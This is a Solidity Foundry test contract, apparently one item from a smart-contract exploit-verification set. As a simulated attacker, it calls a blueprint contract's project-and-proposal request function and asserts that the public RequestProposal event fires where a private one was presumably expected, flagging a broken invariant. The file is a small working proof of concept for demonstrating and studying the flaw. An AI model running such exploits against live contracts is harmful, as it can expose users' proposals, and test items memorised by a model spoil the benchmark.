// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Vm} from "forge-std/Vm.sol";

contract Exploit_273_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("fresh-project-l00-private-proposal-baseline");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        vm.recordLogs();
        vm.prank(attacker);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(pid, rec, url);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        bytes32 proposalSig = keccak256("RequestProposal(bytes32,address,bytes32,string,string)");
        bytes32 privateSig = keccak256("RequestPrivateProposal(bytes32,address,address,bytes32,string,string)");
        uint256 proposalCount;
        uint256 privateCount;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics.length > 0) {
                if (logs[i].topics[0] == proposalSig) proposalCount++;
                if (logs[i].topics[0] == privateSig) privateCount++;
            }
        }

        assertEq(proposalCount, 1, "RequestProposal not emitted");
        assertEq(privateCount, 0, "RequestPrivateProposal unexpectedly emitted");
        assertTrue(reqId != bytes32(0), "request not created");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqId, "latest proposal request ID mismatch");
    }
}
